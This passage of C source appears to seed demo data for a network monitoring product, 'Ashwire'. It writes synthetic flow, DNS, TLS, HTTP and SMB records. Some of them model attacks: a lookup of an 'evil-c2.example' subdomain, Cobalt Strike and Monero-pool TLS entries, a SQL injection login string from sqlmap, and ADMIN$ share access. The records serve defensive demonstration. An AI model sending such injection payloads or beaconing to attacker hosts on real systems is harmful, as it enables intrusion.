    telemetry_record_flow("10.42.0.22", 49112, "45.142.212.61", 8443, 6, IDS_DIR_OUTBOUND,
                          610, 412000, "netflow:10.42.0.1", "", 0, "", "FLOW", 1);
    telemetry_record_dns("10.42.0.199", "1.1.1.1", "x8k2m9q7v3z1p5n4.evil-c2.example", "A",
                         "NXDOMAIN", 1, 1, 1, "local", "");
    telemetry_record_dns("10.42.0.41", "10.42.0.1", "api.github.com", "A",
                         "NOERROR", 1, 0, 0, "local", "");
    telemetry_record_tls("10.42.0.199", "45.142.212.61", 443, IDS_DIR_OUTBOUND,
                         "pool.minexmr.com", "72a589da586844d7f0818ce684948eea",
                         "t13d1516h2_8daaf6152771_e5627efa2ab1", "", "Cobalt Strike", 1);
    telemetry_record_http("10.42.0.199", "10.42.0.10", 80, IDS_DIR_LATERAL,
                          "GET", "prod-web-01.lan", "/login?user=admin'+OR+1=1--", "sqlmap/1.7", 200);
    telemetry_record_smb("10.42.0.199", "10.42.0.15", 445, IDS_DIR_LATERAL,
                         "SMB", "Admin share access: \\\\10.42.0.15\\ADMIN$");
}

void demo_init_all(void) {
    if (!g_demo_active) return;

    demo_seed_scanner();
    demo_seed_atlas_geo();
    demo_seed_warden();
    demo_seed_sonar();
    demo_seed_arbiter_and_block();
    demo_seed_aegis();
    demo_seed_zones();
    demo_seed_dossier_notes();
    demo_seed_storage_history();
    demo_seed_telemetry();
    demo_seed_initial_packets();

    printf("[DEMO] Ashwire demo mode ready: %d hosts, 14 IDS alerts, 5 SONAR targets, "
           "8 ARBITER rules, 7 AEGIS events, live packet stream active.\n",
           DEMO_DEV_COUNT);
    fflush(stdout);
}

void demo_tick(double now_sec) {
    if (!g_demo_active) return;
    if (g_demo_last_tick <= 0.0) {
        g_demo_last_tick = now_sec;
        return;
    }
    /* Her ~0.35 sn'de 1 canli paket enjekte et -> SIPHON + ATLAS 3D canli akar */
    if (now_sec - g_demo_last_tick >= 0.35) {
        g_demo_last_tick = now_sec;
        static int s_tick_step = 90;
        demo_emit_scenario_packet(s_tick_step++, (double)time(NULL));
    }
}
